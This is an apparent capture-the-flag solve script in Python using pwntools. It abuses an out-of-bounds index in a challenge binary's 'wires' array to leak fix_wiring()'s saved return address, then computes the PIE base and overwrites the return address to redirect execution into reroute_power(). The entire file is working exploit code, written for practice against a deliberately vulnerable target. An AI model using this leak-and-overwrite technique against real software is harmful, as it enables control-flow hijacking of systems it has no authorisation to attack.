#!/usr/bin/env python3
# Run from writeup/:
#   python3 solve.py           -> local binary
#   python3 solve.py REMOTE    -> HOST:PORT below
from pwn import *

HOST = "localhost"  # instance: host from the instance panel
PORT = 1337         # instance: 443
SSL = False         # instance: True

elf = ELF("../src/chall", checksec=False)
RET_OFFSET = 0x1677  # instruction after `call fix_wiring` in main

if args.REMOTE:
    io = remote(HOST, PORT, ssl=SSL)
else:
    io = process("./chall", cwd="../src")

# wires[4] = saved rbp, wires[5] = return address of fix_wiring() (into main)
io.sendlineafter(b"> ", b"1")
io.sendlineafter(b"Wire #: ", b"5")
leak = int(io.recvline().split(b"= ")[1], 16)

elf.address = leak - RET_OFFSET  # PIE base
print(f"leak = {leak:#x}, base = {elf.address:#x}, reroute_power = {elf.sym.reroute_power:#x}")

io.sendlineafter(b"> ", b"2")
io.sendlineafter(b"Wire #: ", b"5")
io.sendlineafter(b"(hex): ", hex(elf.sym.reroute_power).encode())

io.sendlineafter(b"> ", b"3")   # fix_wiring() returns into reroute_power()
io.interactive()
